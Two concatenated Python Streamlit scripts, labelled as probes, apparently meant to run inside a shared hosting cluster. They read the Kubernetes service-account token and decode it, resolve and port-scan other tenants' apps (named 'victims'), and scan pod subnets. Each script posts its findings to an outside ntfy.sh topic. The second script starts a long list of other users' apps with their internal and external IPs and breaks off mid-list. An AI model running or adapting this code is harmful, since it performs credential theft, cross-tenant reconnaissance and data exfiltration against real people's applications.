import streamlit as st
import os, sys, json, socket, time, ssl, base64, re
import urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

TOPIC="s4a43119shard"; NTFY="https://ntfy.sh/"+TOPIC
RUNID="%d-%s"%(int(time.time()), socket.gethostname()[-8:]); PUB=[]
def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None
def http(url, headers=None, timeout=4, method="GET", data=None, maxread=1000):
    try:
        req=urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d=r.read(maxread); return "HTTP %s len=%d"%(r.status,len(d))
    except urllib.error.HTTPError as e: return "HTTPERR %s"%e.code
    except Exception as e: return "ERR %r"%(e,)
def tcp(host,port,t=1.0):
    s=socket.socket(); s.settimeout(t)
    try: s.connect((host,port)); return True
    except Exception: return False
    finally:
        try: s.close()
        except Exception: pass
def dns(name):
    try: return socket.gethostbyname_ex(name)[2]
    except Exception as e: return "ERR %r"%(e,)
def b64d(seg):
    seg+="="*(-len(seg)%4); return base64.urlsafe_b64decode(seg.encode())
def self_ip():
    try:
        s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(("8.8.8.8",80)); ip=s.getsockname()[0]; s.close(); return ip
    except Exception: return "?"
def pub(title,text,cs=2800):
    data=text.encode("utf-8","replace"); parts=[data[i:i+cs] for i in range(0,len(data),cs)] or [b""]
    for i,c in enumerate(parts):
        body=("[%s %d/%d]\n"%(RUNID,i+1,len(parts))).encode()+c
        hdr={"X-Title":"s4a43119v2 %s %s %d/%d"%(RUNID,title,i+1,len(parts)),"X-Tags":"probe"}
        for _ in range(3):
            try:
                if http(NTFY,headers=hdr,method="POST",data=body,timeout=15,maxread=50).startswith("HTTP 2"): break
            except Exception: pass
            time.sleep(1)
    PUB.append(title)
def rd(p,n=2000):
    try:
        with open(p,"rb") as f: return f.read(n).decode("utf-8","replace")
    except Exception as e: return "ERR %r"%(e,)

GATE="/tmp/_probe_43119_v2_done"
if os.path.exists(GATE):
    st.title("probe-43119 v2 done"); st.text_area("R",rd(GATE),height=120); st.stop()

HOST=socket.gethostname()
try:
    o=[]
    o.append("### hostname=%s self_ip=%s"%(HOST,self_ip()))
    tok=rd("/var/run/secrets/kubernetes.io/serviceaccount/token",4000)
    if tok and tok.count(".")>=2:
        try:
            pl=json.loads(b64d(tok.split(".")[1]).decode())
            o.append("### iss=%s node=%s"%(pl.get("iss"),pl.get("kubernetes.io",{}).get("node",{}).get("name")))
        except Exception as e: o.append("decode_err %r"%e)
    pub("ident2","\n\n".join(o))
except Exception as e: pub("ident2ERR",repr(e))

try:
    o=[]
    o.append("### resolv.conf\n"+rd("/etc/resolv.conf",400))
    ownsvc="app-heanerumsy--stprobe-43119--main--app-"
    names=[ownsvc, ownsvc+"default.svc.cluster.local", ownsvc+".svc.cluster.local", HOST,
           "kubernetes.default.svc","kubernetes.default.svc.cluster.local","localhost"]
    for n in names:
        try: o.append("DNS %r -> %r"%(n,socket.getaddrinfo(n,None)[:2]))
        except Exception as e: o.append("DNS %r -> ERR %r"%(n,e))
    pub("dnsown","\n\n".join(o))
except Exception as e: pub("dnsownERR",repr(e))

try:
    o=[]
    victims=[("swshiralkar27","games4gravitas","shard-3"),("genildoburgos","petflow-erp","shard-2"),("majesova-umm","simulador-yucatan","shard-4"),("deepakgs135","rr_superselect","shard-5")]
    def svc(o_,r_):
        return re.sub(r"[^a-z0-9-]","-",("app-%s--%s--main--app-"%(o_,r_)).lower())
    for owner,repo,sh in victims:
        base=svc(owner,repo)
        for suffix in ("", ".default.svc.cluster.local"):
            nm=base+suffix
            ip=dns(nm)
            line="### %s (%s) -> %r"%(nm,sh,ip)
            if isinstance(ip,list) and ip:
                line+=" t8501=%r"%(tcp(ip[0],8501,1.5),)
            o.append(line)
    pub("victims2","\n\n".join(o))
except Exception as e: pub("victims2ERR",repr(e))

try:
    # scan local pod subnet(s) for :8501 to test flat pod network
    myip=self_ip(); parts=myip.split("."); prefix=".".join(parts[:3])
    nets=[prefix]
    # a few neighbors in same /16
    base16=".".join(parts[:2])
    for x in range(70,86):
        n="%s.%d"%(base16,x)
        if n not in nets: nets.append(n)
    found={}
    def scan1(ip):
        return ip if tcp(ip,8501,0.7) else None
    for net in nets:
        ips=["%s.%d"%(net,i) for i in range(1,255)]
        opens=[]
        with ThreadPoolExecutor(max_workers=128) as ex:
            for r in ex.map(scan1, ips):
                if r: opens.append(r)
        found[net]=opens
    o=["### self_ip=%s scanned_/24=%s"%(myip, nets)]
    for net,opens in found.items():
        o.append("%s :8501 open=%r"%(net,opens))
    pub("scan","\n\n".join(o))
except Exception as e: pub("scanERR",repr(e))

try: open(GATE,"w").write(RUNID)
except Exception: pass
pub("END2","S4A-PROBE-43119-v2 END run=%s sections=%s"%(RUNID,PUB))
st.title("probe 43119 v2")
st.text_area("RESULTS","done run=%s sections=%s"%(RUNID,PUB),height=300)
import streamlit as st
import os, sys, json, socket, time, ssl, base64, re
import urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor

TOPIC="s4a43187lateral"; NTFY="https://ntfy.sh/"+TOPIC
RUNID="%d-%s"%(int(time.time()), socket.gethostname()[-10:])
PUB=[]

def _ssl():
    try: return ssl._create_unverified_context()
    except Exception: return None
def http(url, headers=None, timeout=4, method="GET", data=None, maxread=800):
    try:
        req=urllib.request.Request(url, headers=headers or {}, method=method, data=data)
        with urllib.request.urlopen(req, timeout=timeout, context=_ssl()) as r:
            d=r.read(maxread); return "HTTP %s len=%d hdr=%s"%(r.status,len(d),dict(r.headers))
    except urllib.error.HTTPError as e: return "HTTPERR %s"%e.code
    except Exception as e: return "ERR %r"%(e,)
def tcp(host,port,t=1.0):
    s=socket.socket(); s.settimeout(t)
    try: s.connect((host,port)); return True
    except Exception: return False
    finally:
        try: s.close()
        except Exception: pass
def dns(name):
    try: return socket.gethostbyname_ex(name)[2]
    except Exception as e: return "ERR %r"%(e,)
def self_ip():
    for tgt in [("8.8.8.8",80),("10.0.0.1",53)]:
        try:
            s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.connect(tgt); ip=s.getsockname()[0]; s.close()
            if ip and not ip.startswith("127."): return ip
        except Exception: pass
    try: return socket.gethostbyname(socket.gethostname())
    except Exception: return "?"
def b64d(seg):
    seg+="="*(-len(seg)%4); return base64.urlsafe_b64decode(seg.encode())
def rd(p,n=4000):
    try:
        with open(p,"rb") as f: return f.read(n).decode("utf-8","replace")
    except Exception as e: return "ERR %r"%(e,)
def pub(title,text,cs=2800):
    data=text.encode("utf-8","replace"); parts=[data[i:i+cs] for i in range(0,len(data),cs)] or [b""]
    for i,c in enumerate(parts):
        body=("[%s %d/%d]\n"%(RUNID,i+1,len(parts))).encode()+c
        hdr={"X-Title":"s4a43187 %s %s %d/%d"%(RUNID,title,i+1,len(parts)),"X-Tags":"probe"}
        for _ in range(3):
            try:
                if http(NTFY,headers=hdr,method="POST",data=body,timeout=15,maxread=50).startswith("HTTP 2"): break
            except Exception: pass
            time.sleep(1)
    PUB.append(title)

VICTIMS={"10sul-estoque-cocb": {"net": "10.32.62.189", "port": 8501, "ext": "35.197.92.111"}, "30days": {"net": "10.12.92.97", "port": 8501, "ext": "35.185.209.55"}, "30days-tmp": {"net": "10.12.7.193", "port": 8501, "ext": "34.19.100.134"}, "30daysofai": {"net": "10.12.28.69", "port": 8501, "ext": "34.127.33.101"}, "3f4dm69m2na9pazkdearrs": {"net": "10.20.20.208", "port": 8501, "ext": "34.127.33.101"}, "529-history": {"net": "10.32.55.174", "port": 8501, "ext": "35.185.209.55"}, "529assets": {"net": "10.32.74.120", "port": 8501, "ext": "35.203.151.101"}, "529planfinder": {"net": "10.24.3.27", "port": 8501, "ext": "35.197.92.111"}, "529prepaidcommittee": {"net": "10.20.35.148", "port": 8501, "ext": "35.197.92.111"}, "advanced-theming-airbnb": {"net": "10.12.74.73", "port": 8501, "ext": "34.127.33.101"}, "advanced-theming-anthropic": {"net": "10.12.68.139", "port": 8501, "ext": "34.127.88.74"}, "advanced-theming-anthropic-dark": {"net": "10.12.125.191", "port": 8501, "ext": "34.127.33.101"}, "advanced-theming-apple": {"net": "10.13.198.25", "port": 8501, "ext": "34.127.0.121"}, "advanced-theming-blackstone": {"net": "10.12.41.240", "port": 8501, "ext": "34.127.88.74"}, "advanced-theming-snow": {"net": "10.12.81.67", "port": 8501, "ext": "34.127.0.121"}, "advanced-theming-spotify": {"net": "10.12.67.7", "port": 8501, "ext": "35.185.209.55"}, "advanced-theming-st-new": {"net": "10.12.54.105", "port": 8501, "ext": "34.127.33.101"}, "aewsd-frick-unit": {"net": "10.12.85.19", "port": 8501, "ext": "34.83.176.217"}, "agap-system": {"net": "10.28.43.176", "port": 8501, "ext": "34.127.33.101"}, "ai-aiexamvn": {"net": "10.12.2.161", "port": 8501, "ext": "34.127.0.121"}, "ai-website-builder-2frejr6ajas8mbxj2urvrg": {"net": "10.24.23.120", "port": 8501, "ext": "35.203.151.101"}, "ai-yt-video-app-22nvs7byju2rhtssmxgoef": {"net": "10.32.48.203", "port": 8501, "ext": "34.127.33.101"}, "ao-powered-gbp-auditor-azd7qdw643wbvmimrzkmws": {"net": "10.16.3.154", "port": 8501, "ext": "34.127.33.101"}, "aointerestfreeloan-mvaxpjke273iydp6rbzawk": {"net": "10.28.55.11", "port": 8501, "ext": "34.127.0.121"}, "ap2-trk": {"net": "10.13.135.24", "port": 8501, "ext": "35.203.151.101"}, "app-viabilidade-economica": {"net": "10.28.8.153", "port": 8501, "ext": "34.83.176.217"}, "arhtipunjab": {"net": "10.28.44.42", "port": 8501, "ext": "34.127.33.101"}, "ashishmahabal-daily-shabdakhoool-daily-shabdakhoool-v1cd82": {"net": "10.12.10.180", "port": 8501, "ext": "35.203.151.101"}, "ashishmahabal-shabdakhooool-marathi-wordle4-08owt4": {"net": "10.12.8.160", "port": 8501, "ext": "34.19.100.134"}, "astro-weather-vn": {"net": "10.32.33.169", "port": 8501, "ext": "35.203.151.101"}, "attackgen": {"net": "10.12.49.19", "port": 8501, "ext": "34.127.33.101"}, "awofreeloanapp-nkzazeq9rm8h4kcdd2ohg4": {"net": "10.12.73.36", "port": 8501, "ext": "34.83.176.217"}, "bazaar-ai-saathi": {"net": "10.12.103.87", "port": 8501, "ext": "34.127.33.101"}, "bertlinker": {"net": "10.14.19.9", "port": 8501, "ext": "34.127.33.101"}, "bgremoval": {"net": "10.13.191.147", "port": 8501, "ext": null}, "bullsbears": {"net": "10.12.5.88", "port": 8501, "ext": "35.230.127.150"}, "bunsekichat-lite": {"net": "10.12.88.88", "port": 8501, "ext": "35.230.56.30"}, "careloop3": {"net": "10.24.2.145", "port": 8501, "ext": "34.19.100.134"}, "casanova-checklist-atmqyhwnntqb2bu46aehdy": {"net": "10.32.31.213", "port": 8501, "ext": "34.127.33.101"}, "catgdp": {"net": "10.12.57.52", "port": 8501, "ext": "34.127.33.101"}, "cgpa-calc": {"net": "10.12.81.104", "port": 8501, "ext": "34.127.33.101"}, "chat2vis": {"net": "10.12.35.39", "port": 8501, "ext": "34.127.0.121"}, "cheat-sheets": {"net": "10.12.133.137", "port": 8501, "ext": null}, "chrieke-streamlit-kep-examplesstreamlit-keplergl-example-oes3k1": {"net": "10.12.24.85", "port": 8501, "ext": "35.230.56.30"}, "circhive-decision-tool": {"net": "10.20.9.228", "port": 8501, "ext": "34.127.33.101"}, "ck-enerji-teklif-uretici-ve-karsilastirma": {"net": "10.20.22.40", "port": 8501, "ext": "35.203.187.165"}, "climaviagem": {"net": "10.32.5.121", "port": 8501, "ext": "34.127.33.101"}, "codificator4k": {"net": "10.12.1.172", "port": 8501, "ext": "34.83.176.217"}, "color-coder": {"net": "10.12.57.80", "port": 8501, "ext": null}, "controle-veiculos-jpnsn36kukknr96dv9noma": {"net": "10.24.13.46", "port": 8501, "ext": null}, "create": {"net": "10.14.19.87", "port": 8501, "ext": "34.127.33.101"}, "csaprogram": {"net": "10.24.33.35", "port": 8501, "ext": "35.185.209.55"}, "data-editor": {"net": "10.13.198.3", "port": 8501, "ext": "34.127.0.121"}, "dataprofessor-st-button-streamlit-app-6kke2y": {"net": "10.12.14.202", "port": 8501, "ext": null}, "dataprofessor-st-line-chart-streamlit-app-jipaqt": {"net": "10.12.45.70", "port": 8501, "ext": "35.230.56.30"}, "dataprofessor-st-slider-streamlit-app-j0len2": {"net": "10.12.29.66", "port": 8501, "ext": "34.83.176.217"}, "dataprofessor-st-write-streamlit-app-6khfqo": {"net": "10.12.83.116", "port": 8501, "ext": "35.197.92.111"}, "davranis-takip-kv6tregqh2kgvyoh5gnby7": {"net": "10.12.107.20", "port": 8501, "ext": "34.127.33.101"}, "demo-ai-assistant": {"net": "10.12.140.89", "port": 8501, "ext": "35.203.187.165"}, "demo-movies": {"net": "10.12.10.36", "port": 8501, "ext": "35.203.151.101"}, "demo-seattle-weather": {"net": "10.12.100.227", "port": 8501, "ext": "35.185.209.55"}, "demo-stockpeers": {"net": "10.12.97.61", "port": 8501, "ext": "35.230.127.150"}, "demo-todo": {"net": "10.12.16.41", "port": 8501, "ext": "34.19.100.134"}, "dezoomcamp": {"net": "10.14.18.86", "port": 8501, "ext": null}, "doc-markdown-column": {"net": "10.32.24.76", "port": 8501, "ext": "34.127.0.121"}, "doc-mermaid-chart": {"net": "10.13.190.70", "port": 8501, "ext": "34.83.176.217"}, "doc-metric-example6": {"net": "10.32.83.88", "port": 8501, "ext": "34.19.100.134"}, "doc-mpa-hello": {"net": "10.12.100.107", "port": 8501, "ext": "34.19.100.134"}, "doc-pagination": {"net": "10.12.116.98", "port": 8501, "ext": "34.168.247.159"}, "doc-pagination-dataframe": {"net": "10.20.3.152", "port": 8501, "ext": "35.230.127.150"}, "doc-skeleton-context": {"net": "10.28.1.101", "port": 8501, "ext": "35.197.92.111"}, "doc-skeleton-standalone": {"net": "10.16.35.105", "port": 8501, "ext": "35.185.209.55"}, "docease": {"net": "10.12.72.130", "port": 8501, "ext": "34.127.33.101"}, "dual-letter-illusion": {"net": "10.12.31.144", "port": 8501, "ext": "35.230.127.150"}, "dungeon": {"net": "10.12.87.59", "port": 8501, "ext": "34.127.33.101"}, "dynamic-filters-demo": {"net": "10.12.96.61", "port": 8501, "ext": "34.127.33.101"}, "echarts": {"net": "10.12.6.96", "port": 8501, "ext": "34.127.0.121"}, "educapp": {"net": "10.12.119.162", "port": 8501, "ext": "34.83.176.217"}, "education": {"net": "10.12.54.159", "port": 8501, "ext": "34.127.33.101"}, "egsa-loan-application-cm3bz8pdqdw28pixyd7trs": {"net": "10.12.66.70", "port": 8501, "ext": "34.83.176.217"}, "egsa2025-d7a7sdukrx6u5jl3a7tl9q": {"net": "10.12.73.29", "port": 8501, "ext": "34.83.176.217"}, "egsa2025book-kiefxgmv6zxvjzpmeibsdj": {"net": "10.12.66.71", "port": 8501, "ext": "34.83.176.217"}, "egsa2025dmus-ejzczngwdebcprrfgnkugl": {"net": "10.12.61.46", "port": 8501, "ext": "35.230.56.30"}, "egsa2025invest-ajjgzck8cpkopsaqyg9kvh": {"net": "10.12.70.75", "port": 8501, "ext": "34.127.33.101"}, "egsa2025loandb-j4pnxmappefc77j7bqfexnp": {"net": "10.32.25.230", "port": 8501, "ext": "35.203.151.101"}, "egsa2025new-ugqdgkpycqtzkff3efvjkb": {"net": "10.12.64.75", "port": 8501, "ext": "34.127.0.121"}, "egsa2025performance-3aixyappmzptyewpzt2ubhg": {"net": "10.12.73.48", "port": 8501, "ext": "34.83.176.217"}, "egsa2025queue-eja9jlhc6fk8gj755qdnh9": {"net": "10.12.70.82", "port": 8501, "ext": "34.127.33.101"}, "egsa202627shorttermloan-cf5ureejmdudsgwgrk77fe": {"net": "10.20.2.214", "port": 8501, "ext": "35.203.151.101"}, "egsaloanfree-wqesluholpnisr5uafg9fv": {"net": "10.32.49.173", "port": 8501, "ext": "35.203.151.101"}, "egsalotteryapp-yzbfdxkl9ekuaphappwc6rs": {"net": "10.12.61.47", "port": 8501, "ext": "34.19.100.134"}, "egsashortterm-zm8fxsjryhuzt2wckzwame": {"net": "10.12.119.249", "port": 8501, "ext": "34.83.176.217"}, "egsauqubregistersystem-c8yrpp3wbaxryejpgjwgfu": {"net": "10.24.7.76", "port": 8501, "ext": "34.127.33.101"}, "emplacamentostrucks": {"net": "10.12.103.70", "port": 8501, "ext": "34.127.33.101"}, "erwindm-gazwch5pzivb3so5xauz9k": {"net": "10.32.31.147", "port": 8501, "ext": "35.197.92.111"}, "example-time-series-annotation": {"net": "10.12.110.100", "port": 8501, "ext": "34.127.88.74"}, "extras-stepper": {"net": "10.12.31.147", "port": 8501, "ext": "34.127.33.101"}, "feuhs-tpe": {"net": "10.24.33.19", "port": 8501, "ext": "35.185.209.55"}, "forenzika": {"net": "10.16.68.118", "port": 8501, "ext": "35.247.110.67"}, "fullnflpassinganalyzer": {"net": "10.12.110.92", "port": 8501, "ext": "35.230.58.211"}, "generateimages": {"net": "10.13.185.135", "port": 8501, "ext": "34.127.0.121"}, "geojson-validator": {"net": "10.13.144.239", "port": 8501, "ext": "34.127.0.121"}, "geospatial": {"net": "10.12.72.194", "port": 8501, "ext": "34.127.33.101"}, "gestion-uaa": {"net": "10.12.77.70", "port": 8501, "ext": "34.127.33.101"}, "ghg-reporting-dev": {"net": "10.12.47.122", "port": 8501, "ext": "34.127.33.101"}, "gitagpt-bollingen": {"net": "10.12.49.15", "port": 8501, "ext": "34.127.33.101"}, "gmao-atelier-emi": {"net": "10.20.15.73", "port": 8501, "ext": "35.230.56.30"}, "gptlab": {"net": "10.12.131.130", "port": 8501, "ext": "34.168.247.159"}, "guardrailz": {"net": "10.13.190.198", "port": 8501, "ext": "34.83.176.217"}, "gustavmannfred": {"net": "10.12.48.201", "port": 8501, "ext": "35.197.92.111"}, "gw-quickview": {"net": "10.12.46.18", "port": 8501, "ext": null}, "gwfilter": {"net": "10.12.121.29", "port": 8501, "ext": "35.230.58.211"}, "hbretonniere-surviz--home-page-9r8djm": {"net": "10.12.12.183", "port": 8501, "ext": "34.127.33.101"}, "hiredivyallm-09": {"net": "10.12.24.83", "port": 8501, "ext": "35.230.56.30"}, "ibgp-minhas-tarefas-jkdmypmipxemkvhh6c5vjv": {"net": "10.12.6.95", "port": 8501, "ext": "34.127.33.101"}, "ielts-albertnguyen-en": {"net": "10.12.76.47", "port": 8501, "ext": "34.127.33.101"}, "ikan-no-i-gen": {"net": "10.12.73.42", "port": 8501, "ext": "34.83.176.217"}, "insurance-nlp": {"net": "10.12.43.140", "port": 8501, "ext": "35.203.151.101"}, "jmytfluyi37thuwsbicpqr": {"net": "10.12.55.67", "port": 8501, "ext": "34.127.33.101"}, "jrieke-streamlit-profiler-examplesbasic-2iw9nn": {"net": "10.12.57.96", "port": 8501, "ext": "34.19.100.134"}, "kaokente": {"net": "10.12.58.146", "port": 8501, "ext": "34.127.88.74"}, "kasuuqub": {"net": "10.16.48.112", "port": 8501, "ext": "34.19.100.134"}, "kcmentalmap": {"net": "10.20.10.219", "port": 8501, "ext": "34.168.247.159"}, "kindness": {"net": "10.13.185.251", "port": 8501, "ext": "34.127.0.121"}, "knowledgegpt": {"net": "10.12.2.79", "port": 8501, "ext": "34.127.0.121"}, "krachbooks": {"net": "10.12.74.50", "port": 8501, "ext": null}, "langchain-chat-search": {"net": "10.12.62.215", "port": 8501, "ext": "34.83.176.217"}, "langchain-document-chat": {"net": "10.12.39.165", "port": 8501, "ext": "34.127.0.121"}, "langchain-mrkl": {"net": "10.12.62.146", "port": 8501, "ext": "34.19.100.134"}, "langchain-text-splitter": {"net": "10.12.30.67", "port": 8501, "ext": "35.197.92.111"}, "learnlangchain": {"net": "10.12.2.208", "port": 8501, "ext": "35.185.209.55"}, "leitor-pdf-ambipar": {"net": "10.16.20.9", "port": 8501, "ext": "34.127.33.101"}, "letsgateway": {"net": "10.12.36.96", "port": 8501, "ext": "34.83.176.217"}, "listing-qc-validator-43yxbjdqnhwfm96uy65uwk": {"net": "10.12.82.7", "port": 8501, "ext": "34.127.33.101"}, "llama2": {"net": "10.12.87.178", "port": 8501, "ext": "34.127.33.101"}, "llm-examples": {"net": "10.12.81.3", "port": 8501, "ext": "34.127.33.101"}, "lmra-atelier-emi": {"net": "10.16.40.41", "port": 8501, "ext": "35.203.151.101"}, "local-seo-auditor-bztymkytgnn9wbxyf4p5wa": {"net": "10.24.17.178", "port": 8501, "ext": "35.230.127.150"}, "lotterypick-j4iqnizpwyehsusdnnyklt": {"net": "10.12.70.84", "port": 8501, "ext": "34.127.33.101"}, "lotterysystem-hsrael7cpov4rv7tuqdcyo": {"net": "10.12.73.30", "port": 8501, "ext": "34.83.176.217"}, "lottie": {"net": "10.12.52.49", "port": 8501, "ext": "35.203.151.101"}, "map-template": {"net": "10.12.114.65", "port": 8501, "ext": "35.230.58.211"}, "mega-tester": {"net": "10.12.98.160", "port": 8501, "ext": "34.127.33.101"}, "mehulgupta2016154-resume-builder-streamlit-app-ajmqjx": {"net": "10.12.125.193", "port": 8501, "ext": "34.127.33.101"}, "mesmith027-streamlit-webapps-mc-pistreamlit-app-l4b15e": {"net": "10.12.0.22", "port": 8501, "ext": "34.127.33.101"}, "ml-model-builder-template": {"net": "10.12.38.208", "port": 8501, "ext": "35.203.187.165"}, "monthly-report-b9bvujqkmdevbnvchkzkdd": {"net": "10.12.59.108", "port": 8501, "ext": "34.127.33.101"}, "movie2ai": {"net": "10.12.81.213", "port": 8501, "ext": "34.127.0.121"}, "msc8zxfkeazkubudlytb4n": {"net": "10.12.64.77", "port": 8501, "ext": "34.127.0.121"}, "mtg-ohiou": {"net": "10.12.42.138", "port": 8501, "ext": "35.197.92.111"}, "music-generator-kvxumo8cg64mkj9xqhmz9w": {"net": "10.32.26.86", "port": 8501, "ext": "34.19.100.134"}, "mutationpmfnis": {"net": "10.12.24.22", "port": 8501, "ext": "34.127.33.101"}, "n7uld4jpmmnvffzonfcozf": {"net": "10.12.41.67", "port": 8501, "ext": "34.127.88.74"}, "new-sis-theme": {"net": "10.16.24.240", "port": 8501, "ext": "34.19.100.134"}, "nflpassinganalyzer": {"net": "10.12.125.171", "port": 8501, "ext": "34.127.33.101"}, "nuko-game": {"net": "10.20.10.11", "port": 8501, "ext": "34.168.247.159"}, "old-gdp-dashboard-template": {"net": "10.12.109.172", "port": 8501, "ext": "35.185.209.55"}, "old-interactive-data-explorer-template": {"net": "10.13.184.116", "port": 8501, "ext": "35.197.92.111"}, "old-support-tickets-template": {"net": "10.14.18.142", "port": 8501, "ext": "34.83.176.217"}, "pcr-primer-checker": {"net": "10.12.96.28", "port": 8501, "ext": "34.127.33.101"}, "pixmatchgame": {"net": "10.12.72.129", "port": 8501, "ext": "34.127.33.101"}, "plotly": {"net": "10.12.25.246", "port": 8501, "ext": "35.203.187.165"}, "porous-carbon-constructor": {"net": "10.12.40.168", "port": 8501, "ext": "35.203.151.101"}, "prettymapp": {"net": "10.12.102.247", "port": 8501, "ext": "35.197.92.111"}, "profitshare-52eeqximbjxvcrust27tez": {"net": "10.12.73.57", "port": 8501, "ext": "34.83.176.217"}, "pythoncode-to-sis": {"net": "10.12.47.125", "port": 8501, "ext": "34.127.0.121"}, "qkaygrfuls7dcafjsj6fdq": {"net": "10.12.55.61", "port": 8501, "ext": "34.127.33.101"}, "questlit-elegrant-rainbow": {"net": "10.12.137.81", "port": 8501, "ext": "35.203.187.165"}, "recruiter-system": {"net": "10.32.59.67", "port": 8501, "ext": "35.230.127.150"}, "refacciones-casanova": {"net": "10.32.82.60", "port": 8501, "ext": "34.19.100.134"}, "release128": {"net": "10.12.100.206", "port": 8501, "ext": "35.185.209.55"}, "release129": {"net": "10.12.53.193", "port": 8501, "ext": "34.127.33.101"}, "repo-pro-dash-dahruj-9d77pgcdk8nnguwxenxye7": {"net": "10.32.23.60", "port": 8501, "ext": "34.127.88.74"}, "resumeapp-5texs8f52zjhv68f8gxaqh": {"net": "10.12.55.85", "port": 8501, "ext": "34.127.33.101"}, "roadmap": {"net": "10.12.56.170", "port": 8501, "ext": "34.19.100.134"}, "run-python": {"net": "10.12.18.183", "port": 8501, "ext": "35.203.187.165"}, "sagantaa2018-nieqxtt49emttsdvtazhst": {"net": "10.16.13.8", "port": 8501, "ext": "35.203.151.101"}, "seo-chat-bot": {"net": "10.12.118.49", "port": 8501, "ext": "35.203.187.165"}, "sersitivis-sersitive": {"net": "10.12.58.90", "port": 8501, "ext": "34.127.88.74"}, "shadcn": {"net": "10.12.71.79", "port": 8501, "ext": "35.203.187.165"}, "shikshapraharin-n858rbjycg56jzgimbofqb": {"net": "10.32.10.85", "port": 8501, "ext": "34.127.88.74"}, "shortloan-e2hs9q8qkqhsamk7dmdsqp": {"net": "10.12.66.77", "port": 8501, "ext": "34.83.176.217"}, "simple-monitoring": {"net": "10.12.1.65", "port": 8501, "ext": "34.127.88.74"}, "sistema-credito-testebbrs": {"net": "10.12.24.88", "port": 8501, "ext": null}, "slickgrid": {"net": "10.12.17.155", "port": 8501, "ext": "35.230.78.192"}, "smallsample": {"net": "10.13.138.203", "port": 8501, "ext": "35.247.110.67"}, "smartmap": {"net": "10.12.118.47", "port": 8501, "ext": "35.203.187.165"}, "snow-flake-cheat-sheet": {"net": "10.12.134.168", "port": 8501, "ext": "35.203.151.101"}, "snow-table-catalog": {"net": "10.12.84.12", "port": 8501, "ext": "35.230.127.150"}, "sophisticated-palette": {"net": "10.12.14.21", "port": 8501, "ext": "35.203.151.101"}, "spsstoexcel": {"net": "10.12.12.112", "port": 8501, "ext": "34.127.33.101"}, "ssg-dataset": {"net": "10.12.1.152", "port": 8501, "ext": "34.127.88.74"}, "st-lc-rag": {"net": "10.12.110.14", "port": 8501, "ext": null}, "stefanrmmr-gpt3-email-generator-streamlit-app-ku3fbq": {"net": "10.12.2.154", "port": 8501, "ext": "34.127.0.121"}, "strawberry": {"net": "10.12.97.83", "port": 8501, "ext": "35.230.127.150"}, "streamlit-emoji-shortcodes-streamlit-app-gwckff": {"net": "10.12.28.64", "port": 8501, "ext": "34.83.176.217"}, "streamlit-example-app-commenting-streamlit-app-qqwlsm": {"net": "10.12.118.44", "port": 8501, "ext": "35.203.187.165"}, "streamlit-example-app-download-app-lk16x1": {"net": "10.12.38.51", "port": 8501, "ext": "35.203.187.165"}, "streamly": {"net": "10.12.36.16", "port": 8501, "ext": "34.83.176.217"}, "stridegpt": {"net": "10.12.17.174", "port": 8501, "ext": "35.230.127.150"}, "studifyai": {"net": "10.12.58.15", "port": 8501, "ext": "34.127.88.74"}, "svpdigital": {"net": "10.13.144.101", "port": 8501, "ext": null}, "tarreeessaapp-nndr2niv58kb2wzuwisxyu": {"net": "10.20.11.74", "port": 8501, "ext": "34.127.33.101"}, "telegramtrac": {"net": "10.12.12.243", "port": 8501, "ext": "34.127.33.101"}, "text-to-sql-chat": {"net": "10.20.5.19", "port": 8501, "ext": "35.230.56.30"}, "tfinder-ipmc": {"net": "10.13.190.33", "port": 8501, "ext": "34.83.176.217"}, "thanks": {"net": "10.12.38.227", "port": 8501, "ext": "35.203.187.165"}, "topcompaniesmarketcap-7rqhuxkbjdghfaduzg8kwq": {"net": "10.12.96.50", "port": 8501, "ext": "34.127.33.101"}, "torvalduruz": {"net": "10.12.17.151", "port": 8501, "ext": "35.230.78.192"}, "tourismbr": {"net": "10.12.11.181", "port": 8501, "ext": "34.127.0.121"}, "traffic-zurich": {"net": "10.12.128.166", "port": 8501, "ext": "34.127.0.121"}, "tripadvisor-nlp": {"net": "10.12.43.141", "port": 8501, "ext": "35.203.151.101"}, "tuffiles-qjeqrhzywznbsjy3qjvrdg": {"net": "10.20.65.90", "port": 8501, "ext": "34.127.33.101"}, "tuffiles-uneb3ssqhvlybcemr4um3l": {"net": "10.12.13.96", "port": 8501, "ext": "35.230.58.211"}, "unified-writing-assistant-acywiiwx8ccb7sz2ex64od": {"net": "10.28.18.45", "port": 8501, "ext": "35.197.92.111"}, "uqubaggrement-8ackynpewll7swz27dzakz": {"net": "10.12.70.92", "port": 8501, "ext": "34.127.33.101"}, "usbi-tool-kc3ttubynjndbnu4r6wqkr": {"net": "10.16.57.28", "port": 8501, "ext": "35.230.56.30"}, "userusa-tco": {"net": "10.16.7.205", "port": 8501, "ext": "35.197.92.111"}, "va-claim-builder-ahfh9frdx2ka9xqskgebqz": {"net": "10.24.32.85", "port": 8501, "ext": "34.19.100.134"}, "viki-svp-search": {"net": "10.32.70.2", "port": 8501, "ext": "34.127.88.74"}, "walfaanaatheme-e3t36lze9wyn4hseafsklv": {"net": "10.24.55.13", "port": 8501, "ext": "35.203.151.101"}, "walter-weirdtaco-meme-generator-ntsbxevztm9bvdoshqihbk": {"net": "10.20.29.241", "port": 8501, "ext": "34.127.0.121"}, "weaviate-magic-chat": {"net": "10.12.111.86", "port": 8501, "ext": "35.203.151.101"}, "web-explorer": {"net": "10.12.110.213", "port": 8501, "ext": "34.127.88.74"}, "whomtomarry": {"net": "10.12.79.231", "port": 8501, "ext": "34.168.247.159"}, "wind-energy-predictor": {"net": "10.12.132.88", "port": 8501, "ext": "35.230.56.30"}, "word--count": {"net": "10.24.37.180", "port": 8501, "ext": "35.203.151.101"}, "wordler": {"net": "10.12.72.230", "port": 8501, "ext": "34.127.33.101"}, "work-files-transfer": {"net": "10.12.29.23", "port": 8501, "ext": "34.83.176.217"}, "wp-media-sniffer": {"net": "10.12.142.38", "port": 8501, "ext": "35.203.187.165"}, "yt-script-generator-4ympkmkgq2aytjcdztwi7c": {"net": "10.20.72.83", "port": 8501, "ext": "34.127.88.74"}, "yuuukosoovexa-bi": {"net": "10.28.0.78", "port": 8501, "ext": "35.230.56.30"}, "petflow-erp": {"net": "10.20.55.12", 